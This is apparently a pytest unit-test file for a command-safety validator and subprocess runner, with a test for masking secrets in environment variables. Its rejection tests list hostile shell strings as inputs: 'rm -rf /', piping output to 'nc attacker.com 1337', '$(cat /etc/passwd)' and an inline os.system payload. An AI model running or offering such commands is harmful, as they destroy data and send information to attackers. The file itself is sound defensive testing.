"""Security and safe execution unit tests."""

import pytest
from pathlib import Path
from repolens.exceptions import SecurityExecutionError
from repolens.utils.subprocess import CommandResult, SafeCommandRunner, redact_sensitive_env
from repolens.validation.safety import (
    is_safe_command,
    validate_safe_command,
    SAFE_TEST_COMMANDS,
)


def test_safe_test_commands_allowed():
    """Verify standard test commands pass safety validation."""
    for cmd in ["pytest", "python -m pytest", "npm test", "cargo test"]:
        safe, reason = is_safe_command(cmd)
        assert safe is True, f"Expected '{cmd}' to be safe, got: {reason}"
        validate_safe_command(cmd)


def test_shell_injection_and_chaining_blocked():
    """Verify commands containing shell metacharacters are rejected."""
    dangerous = [
        "pytest; rm -rf /",
        "pytest && echo pwned",
        "npm test | nc attacker.com 1337",
        "cargo test `whoami`",
        "pytest $(cat /etc/passwd)",
        "pytest > output.txt",
        "pytest < input.txt",
    ]
    for cmd in dangerous:
        safe, reason = is_safe_command(cmd)
        assert safe is False, f"Expected '{cmd}' to be rejected"
        with pytest.raises(SecurityExecutionError):
            validate_safe_command(cmd)


def test_arbitrary_code_execution_blocked():
    """Verify inline script execution flags are blocked."""
    inline_cmds = [
        "python -c 'import os; os.system(\"calc\")'",
        "python3 -c 'print(1)'",
    ]
    for cmd in inline_cmds:
        safe, reason = is_safe_command(cmd)
        assert safe is False
        assert "Arbitrary code execution" in reason or "shell metacharacters" in reason


def test_safe_command_runner_rejects_metacharacters():
    """Verify SafeCommandRunner refuses shell metacharacters when allow_shell=False."""
    runner = SafeCommandRunner()
    result = runner.run("echo hello; echo world")
    assert not result.success
    assert "Refusing to execute command with shell metacharacters" in result.stderr


def test_safe_command_runner_executes_safe_list():
    """Verify SafeCommandRunner successfully executes a list-based command with shell=False."""
    runner = SafeCommandRunner()
    result = runner.run(["python", "--version"])
    assert result.success
    assert "Python" in (result.stdout + result.stderr)


def test_safe_command_runner_timeout():
    """Verify timeout terminates long-running subprocess."""
    runner = SafeCommandRunner()
    # Run a python sleep for 10 seconds with 1 second timeout
    sleep_code = "import time; time.sleep(10)"
    result = runner.run(["python", "-c", sleep_code], timeout=1)
    assert result.timed_out is True
    assert result.exit_code == -1
    assert "timed out" in result.stderr.lower()


def test_redact_sensitive_env():
    """Verify sensitive environment variables are masked."""
    env = {
        "OPENAI_API_KEY": "sk-1234567890",
        "DATABASE_PASSWORD": "supersecretpassword",
        "JWT_SECRET": "mysecret",
        "PATH": "/usr/bin:/bin",
        "USER": "developer",
    }
    redacted = redact_sensitive_env(env)
    assert redacted["OPENAI_API_KEY"] == "[REDACTED]"
    assert redacted["DATABASE_PASSWORD"] == "[REDACTED]"
    assert redacted["JWT_SECRET"] == "[REDACTED]"
    assert redacted["PATH"] == "/usr/bin:/bin"
    assert redacted["USER"] == "developer"
